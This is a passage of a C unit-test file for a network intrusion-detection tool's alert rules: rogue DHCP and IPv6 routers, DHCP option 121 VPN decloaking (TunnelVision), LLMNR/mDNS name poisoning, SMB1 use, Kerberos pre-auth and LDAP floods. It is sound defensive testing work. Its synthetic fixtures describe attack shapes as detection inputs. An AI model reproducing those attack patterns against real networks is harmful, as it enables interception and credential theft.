    add_dhcp_event(&s, "aa:bb:cc:dd:ee:01", "192.168.1.1", 5 /* ACK */);
    add_dhcp_event(&s, "aa:bb:cc:dd:ee:02", "192.168.1.1", 5);
    alerts_update(&s);
    ASSERT_EQ(find_alert(&s, ALERT_TYPE_ROGUE_DHCP), -1);
}

static void test_rogue_dhcp_two_servers_fires(void) {
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    add_dhcp_event(&s, "aa:bb:cc:dd:ee:01", "192.168.1.1",   5);
    add_dhcp_event(&s, "aa:bb:cc:dd:ee:02", "192.168.1.234", 5);   /* rogue */
    alerts_update(&s);
    int idx = find_alert(&s, ALERT_TYPE_ROGUE_DHCP);
    ASSERT(idx >= 0);
    ASSERT_EQ((int)s.alerts[idx].sev, (int)ALERT_SEV_CRIT);
}

static void test_rogue_dhcp_client_requests_dont_count(void) {
    /* Client-side messages (DISCOVER / REQUEST) carry no server_ip;
     * those alone must not trigger the rule. */
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    add_dhcp_event(&s, "aa:bb:cc:dd:ee:01", "", 1 /* DISCOVER */);
    add_dhcp_event(&s, "aa:bb:cc:dd:ee:02", "", 3 /* REQUEST  */);
    alerts_update(&s);
    ASSERT_EQ(find_alert(&s, ALERT_TYPE_ROGUE_DHCP), -1);
}

/* Kills the sort-loop boundary mutations and the key/detail snprintf
 * mutations: detail and key must list servers in stable alphabetical
 * order regardless of observation order. */
static void test_rogue_dhcp_detail_lists_servers_sorted(void) {
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    /* Seed in non-alphabetical order to prove the sort runs. */
    add_dhcp_event(&s, "aa:bb:cc:dd:ee:01", "192.168.1.234", 5);
    add_dhcp_event(&s, "aa:bb:cc:dd:ee:02", "10.0.0.1",      5);
    add_dhcp_event(&s, "aa:bb:cc:dd:ee:03", "172.16.0.1",    5);
    alerts_update(&s);
    int idx = find_alert(&s, ALERT_TYPE_ROGUE_DHCP);
    ASSERT(idx >= 0);
    const char *d = s.alerts[idx].detail;
    /* Count is announced first. */
    ASSERT(strstr(d, "3 distinct DHCP servers") != NULL);
    /* All three IPs present. */
    const char *p1 = strstr(d, "10.0.0.1");
    const char *p2 = strstr(d, "172.16.0.1");
    const char *p3 = strstr(d, "192.168.1.234");
    ASSERT(p1 != NULL); ASSERT(p2 != NULL); ASSERT(p3 != NULL);
    /* Sorted: 10.0.0.1 < 172.16.0.1 < 192.168.1.234 by strcmp. */
    ASSERT(p1 < p2);
    ASSERT(p2 < p3);
    /* The key is the server SET (#112): rogue_dhcp:<n>:<hash>, the
     * same whichever order the servers were seen in. */
    char first_key[ALERT_KEY_LEN];
    snprintf(first_key, sizeof(first_key), "%s", s.alerts[idx].key);
    ASSERT(strncmp(first_key, "rogue_dhcp:3:", 13) == 0);
    ASSERT_EQ((int)strlen(first_key), 13 + 16);

    alerts_clear();
    seed_state(&s);
    add_dhcp_event(&s, "aa:bb:cc:dd:ee:03", "172.16.0.1",    5);
    add_dhcp_event(&s, "aa:bb:cc:dd:ee:01", "192.168.1.234", 5);
    add_dhcp_event(&s, "aa:bb:cc:dd:ee:02", "10.0.0.1",      5);
    alerts_update(&s);
    idx = find_alert(&s, ALERT_TYPE_ROGUE_DHCP);
    ASSERT(idx >= 0);
    if (idx >= 0) ASSERT_STR(s.alerts[idx].key, first_key);
}

/* Kills the `67` port-literal mutation: the alert must carry the DHCP
 * server port so per-flow pcap export filters the right service. */
static void test_rogue_dhcp_match_port_is_server_port(void) {
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    add_dhcp_event(&s, "aa:bb:cc:dd:ee:01", "10.0.0.1",      5);
    add_dhcp_event(&s, "aa:bb:cc:dd:ee:02", "192.168.1.234", 5);
    alerts_update(&s);
    int idx = find_alert(&s, ALERT_TYPE_ROGUE_DHCP);
    ASSERT(idx >= 0);
    ASSERT_EQ((int)s.alerts[idx].match_port, 67);
    /* match_ip is the alphabetically-first server — the operator's pivot. */
    ASSERT_STR(s.alerts[idx].match_ip, "10.0.0.1");
}

/* ── DHCP option 121 VPN decloak, TunnelVision CVE-2024-3661 (#263) ── */

static void add_dhcp_route_event(sloth_state_t *s, const char *mac,
                                  const char *server_ip, uint32_t router,
                                  const dhcp_route_t *routes, int n) {
    if (s->dhcp_event_count >= MAX_DHCP_EVENTS) return;
    dhcp_event_t *e = &s->dhcp_events[s->dhcp_event_count++];
    memset(e, 0, sizeof(*e));
    snprintf(e->mac,       sizeof(e->mac),       "%s", mac);
    snprintf(e->server_ip, sizeof(e->server_ip), "%s", server_ip);
    e->msg_type = 5;   /* ACK */
    e->router   = router;
    e->route_count = (uint8_t)(n > MAX_DHCP_ROUTES ? MAX_DHCP_ROUTES : n);
    if (e->route_count > 0)
        memcpy(e->routes, routes, sizeof(*routes) * (size_t)e->route_count);
    e->last_seen = time(NULL);
}

static void test_dhcp_opt121_default_route_fires(void) {
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    dhcp_route_t r = { 0, 0, 0x0A0A0A01u };  /* 0.0.0.0/0 -> 10.10.10.1 */
    add_dhcp_route_event(&s, "aa:bb:cc:dd:ee:01", "192.168.1.200",
                          0x0A0A0A02u, &r, 1);
    alerts_update(&s);
    int idx = find_alert(&s, ALERT_TYPE_DHCP_OPT121_VPN_DECLOAK);
    ASSERT(idx >= 0);
    if (idx >= 0) ASSERT_EQ((int)s.alerts[idx].sev, (int)ALERT_SEV_WARN);
}

static void test_dhcp_opt121_public_host_32_fires(void) {
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    dhcp_route_t r = { 32, 0x08080808u, 0x0A0A0A02u };  /* 8.8.8.8/32 */
    add_dhcp_route_event(&s, "aa:bb:cc:dd:ee:01", "192.168.1.200",
                          0x0A0A0A01u, &r, 1);
    alerts_update(&s);
    ASSERT(find_alert(&s, ALERT_TYPE_DHCP_OPT121_VPN_DECLOAK) >= 0);
}

/* The issue's negative fixture: a corporate split-tunnel gateway that
 * advertises option 121 for its own /16, routed back to the gateway
 * this same message assigned — not a decloak. */
static void test_dhcp_opt121_private_to_own_gateway_no_fire(void) {
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    uint32_t gw = 0x0A0A0A01u;
    dhcp_route_t r = { 16, 0xAC100000u, gw };  /* 172.16.0.0/16 -> own gw */
    add_dhcp_route_event(&s, "aa:bb:cc:dd:ee:01", "192.168.1.200", gw, &r, 1);
    alerts_update(&s);
    ASSERT_EQ(find_alert(&s, ALERT_TYPE_DHCP_OPT121_VPN_DECLOAK), -1);
}

static void test_dhcp_opt121_private_to_other_gateway_fires(void) {
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    dhcp_route_t r = { 16, 0xAC100000u, 0x0A0A0A99u };  /* not the own gw */
    add_dhcp_route_event(&s, "aa:bb:cc:dd:ee:01", "192.168.1.200",
                          0x0A0A0A01u, &r, 1);
    alerts_update(&s);
    ASSERT(find_alert(&s, ALERT_TYPE_DHCP_OPT121_VPN_DECLOAK) >= 0);
}

static void test_dhcp_opt121_no_routes_no_fire(void) {
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    add_dhcp_route_event(&s, "aa:bb:cc:dd:ee:01", "192.168.1.200",
                          0x0A0A0A01u, NULL, 0);
    alerts_update(&s);
    ASSERT_EQ(find_alert(&s, ALERT_TYPE_DHCP_OPT121_VPN_DECLOAK), -1);
}

/* Same server, same dangerous shape, observed again (e.g. on renewal):
 * one incident, not a second. */
static void test_dhcp_opt121_same_shape_one_incident(void) {
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    dhcp_route_t r = { 0, 0, 0x0A0A0A01u };
    add_dhcp_route_event(&s, "aa:bb:cc:dd:ee:01", "192.168.1.200",
                          0x0A0A0A02u, &r, 1);
    add_dhcp_route_event(&s, "aa:bb:cc:dd:ee:02", "192.168.1.200",
                          0x0A0A0A02u, &r, 1);
    alerts_update(&s);
    int n = 0;
    for (int i = 0; i < s.alert_count; i++)
        if (s.alerts[i].type == ALERT_TYPE_DHCP_OPT121_VPN_DECLOAK) n++;
    ASSERT_EQ(n, 1);
}

static void test_dhcp_opt121_match_ip_and_port(void) {
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    dhcp_route_t r = { 0, 0, 0x0A0A0A01u };
    add_dhcp_route_event(&s, "aa:bb:cc:dd:ee:01", "192.168.1.200",
                          0x0A0A0A02u, &r, 1);
    alerts_update(&s);
    int idx = find_alert(&s, ALERT_TYPE_DHCP_OPT121_VPN_DECLOAK);
    ASSERT(idx >= 0);
    if (idx < 0) return;
    ASSERT_STR(s.alerts[idx].match_ip, "192.168.1.200");
    ASSERT_EQ((int)s.alerts[idx].match_port, 67);
    ASSERT(strstr(s.alerts[idx].detail, "192.168.1.200") != NULL);
    ASSERT(strstr(s.alerts[idx].detail, "0.0.0.0/0->10.10.10.1") != NULL);
}

/* ── NR_POISON — #220's rule (a), research/tools/responder.md ──── */

static time_t g_nrp_wall;
static time_t nrp_wall(void) { return g_nrp_wall; }

static void test_nr_poison_at_threshold_fires(void) {
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    g_nrp_wall = 1000;
    sloth_clock_test_set(NULL, nrp_wall);
    name_res_feed("10.0.0.5", "FILESERVER", NAME_RES_PROTO_LLMNR, 1000);
    name_res_feed("10.0.0.5", "PRINTER", NAME_RES_PROTO_LLMNR, 1000);
    name_res_feed("10.0.0.5", "WPAD", NAME_RES_PROTO_LLMNR, 1000);
    alerts_update(&s);
    int idx = find_alert(&s, ALERT_TYPE_NR_POISON);
    ASSERT(idx >= 0);
    if (idx >= 0) ASSERT_EQ((int)s.alerts[idx].sev, (int)ALERT_SEV_WARN);
}

/* The research note's own floor: an RFC 4795/1001 host answering for
 * two names must not fire the default rule. */
static void test_nr_poison_below_threshold_no_fire(void) {
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    g_nrp_wall = 1000;
    sloth_clock_test_set(NULL, nrp_wall);
    name_res_feed("10.0.0.5", "FILESERVER", NAME_RES_PROTO_LLMNR, 1000);
    name_res_feed("10.0.0.5", "PRINTER", NAME_RES_PROTO_LLMNR, 1000);
    alerts_update(&s);
    ASSERT_EQ(find_alert(&s, ALERT_TYPE_NR_POISON), -1);
}

/* A name that has aged out of name_res_feed.c's fixed 900s window by
 * the time the rule runs does not count toward N. */
static void test_nr_poison_names_outside_window_do_not_count(void) {
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    name_res_feed("10.0.0.5", "FILESERVER", NAME_RES_PROTO_LLMNR, 1000);
    name_res_feed("10.0.0.5", "PRINTER", NAME_RES_PROTO_LLMNR, 1000);
    name_res_feed("10.0.0.5", "WPAD", NAME_RES_PROTO_LLMNR, 1000);
    g_nrp_wall = 1000 + NAME_RES_FEED_WINDOW_S + 1;
    sloth_clock_test_set(NULL, nrp_wall);
    alerts_update(&s);
    ASSERT_EQ(find_alert(&s, ALERT_TYPE_NR_POISON), -1);
}

/* Two responders over threshold at once: two incidents, not a shared
 * one — each keys on its own address (#112). */
static void test_nr_poison_two_responders_two_incidents(void) {
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    g_nrp_wall = 1000;
    sloth_clock_test_set(NULL, nrp_wall);
    name_res_feed("10.0.0.5", "FILESERVER", NAME_RES_PROTO_LLMNR, 1000);
    name_res_feed("10.0.0.5", "PRINTER", NAME_RES_PROTO_LLMNR, 1000);
    name_res_feed("10.0.0.5", "WPAD", NAME_RES_PROTO_LLMNR, 1000);
    name_res_feed("10.0.0.9", "ONE", NAME_RES_PROTO_LLMNR, 1000);
    name_res_feed("10.0.0.9", "TWO", NAME_RES_PROTO_LLMNR, 1000);
    name_res_feed("10.0.0.9", "THREE", NAME_RES_PROTO_LLMNR, 1000);
    alerts_update(&s);
    int n = 0;
    for (int i = 0; i < s.alert_count; i++)
        if (s.alerts[i].type == ALERT_TYPE_NR_POISON) n++;
    ASSERT_EQ(n, 2);
}

static void test_nr_poison_match_ip_and_detail(void) {
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    g_nrp_wall = 1000;
    sloth_clock_test_set(NULL, nrp_wall);
    name_res_feed("10.0.0.5", "FILESERVER", NAME_RES_PROTO_LLMNR, 1000);
    name_res_feed("10.0.0.5", "PRINTER", NAME_RES_PROTO_LLMNR, 1000);
    name_res_feed("10.0.0.5", "WPAD", NAME_RES_PROTO_LLMNR, 1000);
    alerts_update(&s);
    int idx = find_alert(&s, ALERT_TYPE_NR_POISON);
    ASSERT(idx >= 0);
    if (idx < 0) return;
    ASSERT_STR(s.alerts[idx].match_ip, "10.0.0.5");
    ASSERT(strstr(s.alerts[idx].detail, "10.0.0.5") != NULL);
    ASSERT(strstr(s.alerts[idx].detail, "3 distinct") != NULL);
}

/* nr.poison_n is operator-tunable (#220's owner ruling: N is an
 * operator setting). Lowered to 2, two distinct names must now fire. */
static void test_nr_poison_respects_tune_n(void) {
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    g_nrp_wall = 1000;
    sloth_clock_test_set(NULL, nrp_wall);
    ASSERT_EQ(tune_set_id(TUNE_NR_POISON_N, 2), 1);
    name_res_feed("10.0.0.5", "FILESERVER", NAME_RES_PROTO_LLMNR, 1000);
    name_res_feed("10.0.0.5", "PRINTER", NAME_RES_PROTO_LLMNR, 1000);
    alerts_update(&s);
    ASSERT(find_alert(&s, ALERT_TYPE_NR_POISON) >= 0);
}

/* The same tune knob raised must hold off a count the default would
 * have fired on — the other half of the same claim, so a mutation
 * that ignores tune_val() entirely cannot pass both tests. */
static void test_nr_poison_respects_tune_n_raised(void) {
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    g_nrp_wall = 1000;
    sloth_clock_test_set(NULL, nrp_wall);
    ASSERT_EQ(tune_set_id(TUNE_NR_POISON_N, 4), 1);
    name_res_feed("10.0.0.5", "FILESERVER", NAME_RES_PROTO_LLMNR, 1000);
    name_res_feed("10.0.0.5", "PRINTER", NAME_RES_PROTO_LLMNR, 1000);
    name_res_feed("10.0.0.5", "WPAD", NAME_RES_PROTO_LLMNR, 1000);
    alerts_update(&s);
    ASSERT_EQ(find_alert(&s, ALERT_TYPE_NR_POISON), -1);
}

/* ── NR_POISON, mDNS split — #288's field data ─────────────────── */

/* The issue's own worked example: an avahi-style host answering 4
 * distinct mDNS names in the window must not fire — the default
 * nr.poison_n_mdns (8) is not reached, and nr.poison_n (3) is never
 * consulted because there are no non-mDNS answers at all. */
static void test_nr_poison_mdns_only_below_mdns_threshold_no_fire(void) {
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    g_nrp_wall = 1000;
    sloth_clock_test_set(NULL, nrp_wall);
    name_res_feed("10.0.0.68", "host.local", NAME_RES_PROTO_MDNS, 1000);
    name_res_feed("10.0.0.68", "host-svc1.local", NAME_RES_PROTO_MDNS, 1000);
    name_res_feed("10.0.0.68", "host-svc2.local", NAME_RES_PROTO_MDNS, 1000);
    name_res_feed("10.0.0.68", "host-sleep.local", NAME_RES_PROTO_MDNS, 1000);
    alerts_update(&s);
    ASSERT_EQ(find_alert(&s, ALERT_TYPE_NR_POISON), -1);
}

/* An mDNS-only responder that does reach the higher bar is still a
 * candidate — the rule is split by protocol, not disabled for mDNS. */
static void test_nr_poison_mdns_only_at_mdns_threshold_fires(void) {
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    g_nrp_wall = 1000;
    sloth_clock_test_set(NULL, nrp_wall);
    char name[16];
    for (int i = 0; i < NAME_RES_POISON_N_MDNS_DEFAULT; i++) {
        snprintf(name, sizeof(name), "n%d.local", i);
        name_res_feed("10.0.0.68", name, NAME_RES_PROTO_MDNS, 1000);
    }
    alerts_update(&s);
    ASSERT(find_alert(&s, ALERT_TYPE_NR_POISON) >= 0);
}

/* The issue's second worked example: the same host answering 3
 * distinct LLMNR names (no mDNS at all) still fires at the default
 * nr.poison_n — unchanged behaviour for a genuine LLMNR/NBT-NS
 * poisoner. */
static void test_nr_poison_llmnr_only_still_fires_at_default_n(void) {
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    g_nrp_wall = 1000;
    sloth_clock_test_set(NULL, nrp_wall);
    name_res_feed("10.0.0.68", "ONE", NAME_RES_PROTO_LLMNR, 1000);
    name_res_feed("10.0.0.68", "TWO", NAME_RES_PROTO_LLMNR, 1000);
    name_res_feed("10.0.0.68", "THREE", NAME_RES_PROTO_LLMNR, 1000);
    alerts_update(&s);
    ASSERT(find_alert(&s, ALERT_TYPE_NR_POISON) >= 0);
}

/* mDNS answers must not help a responder reach the regular, low bar:
 * 2 LLMNR (below nr.poison_n=3 alone) plus 3 mDNS reaches a total of 5,
 * which the pre-#288 rule would have fired on (it read the plain
 * total against nr.poison_n) but the split rule must not, since 5 is
 * also below nr.poison_n_mdns (8) and the non-mDNS count alone (2) is
 * below nr.poison_n (3). */
static void test_nr_poison_mdns_answers_do_not_help_reach_the_low_bar(void) {
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    g_nrp_wall = 1000;
    sloth_clock_test_set(NULL, nrp_wall);
    name_res_feed("10.0.0.68", "ONE", NAME_RES_PROTO_LLMNR, 1000);
    name_res_feed("10.0.0.68", "TWO", NAME_RES_PROTO_LLMNR, 1000);
    name_res_feed("10.0.0.68", "a.local", NAME_RES_PROTO_MDNS, 1000);
    name_res_feed("10.0.0.68", "b.local", NAME_RES_PROTO_MDNS, 1000);
    name_res_feed("10.0.0.68", "c.local", NAME_RES_PROTO_MDNS, 1000);
    alerts_update(&s);
    ASSERT_EQ(find_alert(&s, ALERT_TYPE_NR_POISON), -1);
}

/* detail breaks the total down by protocol (#288 item 3: an operator
 * could not previously tell which protocol drove an NR_POISON
 * incident). */
static void test_nr_poison_detail_shows_the_non_mdns_breakdown(void) {
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    g_nrp_wall = 1000;
    sloth_clock_test_set(NULL, nrp_wall);
    name_res_feed("10.0.0.68", "ONE", NAME_RES_PROTO_LLMNR, 1000);
    name_res_feed("10.0.0.68", "TWO", NAME_RES_PROTO_LLMNR, 1000);
    name_res_feed("10.0.0.68", "THREE", NAME_RES_PROTO_LLMNR, 1000);
    name_res_feed("10.0.0.68", "a.local", NAME_RES_PROTO_MDNS, 1000);
    alerts_update(&s);
    int idx = find_alert(&s, ALERT_TYPE_NR_POISON);
    ASSERT(idx >= 0);
    if (idx < 0) return;
    ASSERT(strstr(s.alerts[idx].detail, "4 distinct") != NULL);
    ASSERT(strstr(s.alerts[idx].detail, "3 via LLMNR/NBT-NS") != NULL);
}

/* nr.poison_n_mdns is operator-tunable, same shape as nr.poison_n's
 * pair above: lowered, a count the default would not have reached now
 * fires; raised, a count the default would have reached no longer
 * does. Both use mDNS-only responders so nr.poison_n is never in play. */
static void test_nr_poison_respects_tune_n_mdns_lowered(void) {
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    g_nrp_wall = 1000;
    sloth_clock_test_set(NULL, nrp_wall);
    ASSERT_EQ(tune_set_id(TUNE_NR_POISON_N_MDNS, 4), 1);
    name_res_feed("10.0.0.68", "a.local", NAME_RES_PROTO_MDNS, 1000);
    name_res_feed("10.0.0.68", "b.local", NAME_RES_PROTO_MDNS, 1000);
    name_res_feed("10.0.0.68", "c.local", NAME_RES_PROTO_MDNS, 1000);
    name_res_feed("10.0.0.68", "d.local", NAME_RES_PROTO_MDNS, 1000);
    alerts_update(&s);
    ASSERT(find_alert(&s, ALERT_TYPE_NR_POISON) >= 0);
}

static void test_nr_poison_respects_tune_n_mdns_raised(void) {
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    g_nrp_wall = 1000;
    sloth_clock_test_set(NULL, nrp_wall);
    ASSERT_EQ(tune_set_id(TUNE_NR_POISON_N_MDNS, 6), 1);
    name_res_feed("10.0.0.68", "a.local", NAME_RES_PROTO_MDNS, 1000);
    name_res_feed("10.0.0.68", "b.local", NAME_RES_PROTO_MDNS, 1000);
    name_res_feed("10.0.0.68", "c.local", NAME_RES_PROTO_MDNS, 1000);
    name_res_feed("10.0.0.68", "d.local", NAME_RES_PROTO_MDNS, 1000);
    alerts_update(&s);
    ASSERT_EQ(find_alert(&s, ALERT_TYPE_NR_POISON), -1);
}

/* ── Rogue RA (IPv6) — mirrors the rogue-DHCP rule set ──── */

static void seed_ndp_ra(sloth_state_t *s, const char *src_ip,
                         uint16_t router_lifetime) {
    if (s->ndp_ra_count >= MAX_NDP_RAS) return;
    ndp_ra_event_t *e = &s->ndp_ras[s->ndp_ra_count++];
    memset(e, 0, sizeof(*e));
    snprintf(e->src_ip, sizeof(e->src_ip), "%s", src_ip);
    e->router_lifetime = router_lifetime;
    e->last_seen       = time(NULL);
    e->count           = 1;
}

static void test_rogue_ra_single_router_no_fire(void) {
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    seed_ndp_ra(&s, "fe80::1", 1800);
    alerts_update(&s);
    ASSERT_EQ(find_alert(&s, ALERT_TYPE_ROGUE_RA), -1);
}

static void test_rogue_ra_two_routers_fires(void) {
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    seed_ndp_ra(&s, "fe80::1",   1800);
    seed_ndp_ra(&s, "fe80::dead", 1800);   /* rogue */
    alerts_update(&s);
    int idx = find_alert(&s, ALERT_TYPE_ROGUE_RA);
    ASSERT(idx >= 0);
    ASSERT_EQ((int)s.alerts[idx].sev, (int)ALERT_SEV_CRIT);
}

/* router_lifetime == 0 means "I'm not a default router" — those
 * advertisers must not count toward the rogue threshold even if
 * multiple of them are present (a "router" with lifetime 0 is just
 * a host saying "ignore me for routing"). */
static void test_rogue_ra_zero_lifetime_dont_count(void) {
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    seed_ndp_ra(&s, "fe80::1",   1800);
    seed_ndp_ra(&s, "fe80::a",   0);
    seed_ndp_ra(&s, "fe80::b",   0);
    alerts_update(&s);
    ASSERT_EQ(find_alert(&s, ALERT_TYPE_ROGUE_RA), -1);
}

static void test_rogue_ra_detail_lists_routers_sorted(void) {
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    /* Seed in non-alphabetical order to prove the sort runs. */
    seed_ndp_ra(&s, "fe80::ffff", 1800);
    seed_ndp_ra(&s, "fe80::1",    1800);
    seed_ndp_ra(&s, "fe80::aaaa", 1800);
    alerts_update(&s);
    int idx = find_alert(&s, ALERT_TYPE_ROGUE_RA);
    ASSERT(idx >= 0);
    const char *d = s.alerts[idx].detail;
    ASSERT(strstr(d, "3 distinct IPv6 routers") != NULL);
    const char *p1 = strstr(d, "fe80::1");
    const char *p2 = strstr(d, "fe80::aaaa");
    const char *p3 = strstr(d, "fe80::ffff");
    ASSERT(p1 != NULL); ASSERT(p2 != NULL); ASSERT(p3 != NULL);
    ASSERT(p1 < p2);
    ASSERT(p2 < p3);
    ASSERT(strstr(s.alerts[idx].key,
                  "fe80::1,fe80::aaaa,fe80::ffff") != NULL);
    /* match_ip is the alphabetically-first router. */
    ASSERT_STR(s.alerts[idx].match_ip, "fe80::1");
}

/* Kills the dup-detection on the router-IP collection loop: same
 * router observed twice (e.g. as two RA frames in the same poll)
 * must count as one router. */
static void test_rogue_ra_dedup_same_router(void) {
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    for (int i = 0; i < 5; i++) seed_ndp_ra(&s, "fe80::1", 1800);
    alerts_update(&s);
    ASSERT_EQ(find_alert(&s, ALERT_TYPE_ROGUE_RA), -1);
}

/* ── SMB1 use ───────────────────────────────────────────── */

static void seed_smb_session(sloth_state_t *s, const char *client_ip,
                              const char *server_ip, uint16_t server_port,
                              const char *dialect) {
    if (s->smb_session_count >= MAX_SMB_SESSIONS) return;
    smb_session_t *e = &s->smb_sessions[s->smb_session_count++];
    memset(e, 0, sizeof(*e));
    snprintf(e->client_ip, sizeof(e->client_ip), "%s", client_ip);
    snprintf(e->server_ip, sizeof(e->server_ip), "%s", server_ip);
    e->server_port = server_port;
    snprintf(e->dialect, sizeof(e->dialect), "%s", dialect);
    e->last_seen = time(NULL);
    e->count     = 3;
}

static void test_smb1_use_fires_on_smb1_session(void) {
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    seed_smb_session(&s, "10.0.0.5", "10.0.0.10", 445, "SMB1");
    alerts_update(&s);
    int idx = find_alert(&s, ALERT_TYPE_SMB1_USE);
    ASSERT(idx >= 0);
    ASSERT_EQ((int)s.alerts[idx].sev, (int)ALERT_SEV_CRIT);
    ASSERT_STR(s.alerts[idx].match_ip, "10.0.0.10");
    ASSERT_EQ((int)s.alerts[idx].match_port, 445);
    ASSERT(strstr(s.alerts[idx].detail, "SMBv1") != NULL);
    ASSERT(strstr(s.alerts[idx].detail, "10.0.0.5")  != NULL);
    ASSERT(strstr(s.alerts[idx].detail, "10.0.0.10") != NULL);
}

static void test_smb1_use_no_fire_on_smb2(void) {
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    seed_smb_session(&s, "10.0.0.5", "10.0.0.10", 445, "SMB2");
    alerts_update(&s);
    ASSERT_EQ(find_alert(&s, ALERT_TYPE_SMB1_USE), -1);
}

/* Each distinct (client, server, port) gets its own alert so an
 * operator can pivot to the specific endpoint pair that needs the
 * SMBv1 disable / patch. */
static void test_smb1_use_separate_alert_per_session(void) {
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    seed_smb_session(&s, "10.0.0.5", "10.0.0.10", 445, "SMB1");
    seed_smb_session(&s, "10.0.0.6", "10.0.0.11", 139, "SMB1");
    alerts_update(&s);
    int count = 0;
    for (int k = 0; k < s.alert_count; k++) {
        if (s.alerts[k].type == ALERT_TYPE_SMB1_USE) count++;
    }
    ASSERT_EQ(count, 2);
}

/* ── Kerberos preauth burst ─────────────────────────────── */

static void seed_kerb_event(sloth_state_t *s, const char *src_ip,
                             int preauth_failed_count) {
    if (s->kerb_event_count >= MAX_KERB_EVENTS) return;
    kerb_event_t *e = &s->kerb_events[s->kerb_event_count++];
    memset(e, 0, sizeof(*e));
    snprintf(e->src_ip, sizeof(e->src_ip), "%s", src_ip);
    e->preauth_failed_count = preauth_failed_count;
    e->last_seen = time(NULL);
}

/* The rule's threshold is 5 — fire at exactly 5. */
static void test_kerb_preauth_burst_fires_at_threshold(void) {
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    seed_kerb_event(&s, "10.0.0.5", 5);
    alerts_update(&s);
    int idx = find_alert(&s, ALERT_TYPE_KERB_PREAUTH_BURST);
    ASSERT(idx >= 0);
    ASSERT_EQ((int)s.alerts[idx].sev, (int)ALERT_SEV_CRIT);
    ASSERT_STR(s.alerts[idx].match_ip, "10.0.0.5");
    ASSERT_EQ((int)s.alerts[idx].match_port, 88);
    ASSERT(strstr(s.alerts[idx].detail, "5 Kerberos pre-auth") != NULL);
}

static void test_kerb_preauth_burst_below_threshold_no_fire(void) {
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    seed_kerb_event(&s, "10.0.0.5", 4);
    alerts_update(&s);
    ASSERT_EQ(find_alert(&s, ALERT_TYPE_KERB_PREAUTH_BURST), -1);
}

/* Each spraying source gets its own alert — pivots cleanly. */
static void test_kerb_preauth_burst_per_source(void) {
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    seed_kerb_event(&s, "10.0.0.5", 8);
    seed_kerb_event(&s, "10.0.0.6", 12);
    alerts_update(&s);
    int count = 0;
    for (int k = 0; k < s.alert_count; k++) {
        if (s.alerts[k].type == ALERT_TYPE_KERB_PREAUTH_BURST) count++;
    }
    ASSERT_EQ(count, 2);
}

/* ── LDAP search flood ──────────────────────────────────── */

static void seed_ldap_event(sloth_state_t *s, const char *src_ip,
                             int search_count) {
    if (s->ldap_event_count >= MAX_LDAP_EVENTS) return;
    ldap_event_t *e = &s->ldap_events[s->ldap_event_count++];
    memset(e, 0, sizeof(*e));
    snprintf(e->src_ip, sizeof(e->src_ip), "%s", src_ip);
    e->search_count = search_count;
    e->last_seen    = time(NULL);
}

static void test_ldap_search_flood_fires_at_threshold(void) {
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    seed_ldap_event(&s, "10.0.0.5", 50);
    alerts_update(&s);
    int idx = find_alert(&s, ALERT_TYPE_LDAP_SEARCH_FLOOD);
    ASSERT(idx >= 0);
    ASSERT_EQ((int)s.alerts[idx].sev, (int)ALERT_SEV_CRIT);
    ASSERT_STR(s.alerts[idx].match_ip, "10.0.0.5");
    ASSERT_EQ((int)s.alerts[idx].match_port, 389);
    ASSERT(strstr(s.alerts[idx].detail, "50 LDAP") != NULL);
}

static void test_ldap_search_flood_below_threshold_no_fire(void) {
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    seed_ldap_event(&s, "10.0.0.5", 49);
    alerts_update(&s);
    ASSERT_EQ(find_alert(&s, ALERT_TYPE_LDAP_SEARCH_FLOOD), -1);
}

static void test_ldap_search_flood_per_source(void) {
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    seed_ldap_event(&s, "10.0.0.5", 100);
    seed_ldap_event(&s, "10.0.0.6", 75);
    alerts_update(&s);
    int count = 0;
    for (int k = 0; k < s.alert_count; k++) {
        if (s.alerts[k].type == ALERT_TYPE_LDAP_SEARCH_FLOOD) count++;
    }
    ASSERT_EQ(count, 2);
}

/* ── BGP NOTIFICATION burst ─────────────────────────────── */

static void seed_bgp_session(sloth_state_t *s, const char *peer_a,
                              const char *peer_b, int notif_count) {
    if (s->bgp_session_count >= MAX_BGP_SESSIONS) return;
    bgp_session_t *e = &s->bgp_sessions[s->bgp_session_count++];
    memset(e, 0, sizeof(*e));
    snprintf(e->peer_a, sizeof(e->peer_a), "%s", peer_a);
    snprintf(e->peer_b, sizeof(e->peer_b), "%s", peer_b);
    e->notification_count = notif_count;
    e->last_seen          = time(NULL);
}

static void test_bgp_notification_burst_fires_at_threshold(void) {
    alerts_clear();
    sloth_state_t s; seed_state(&s);
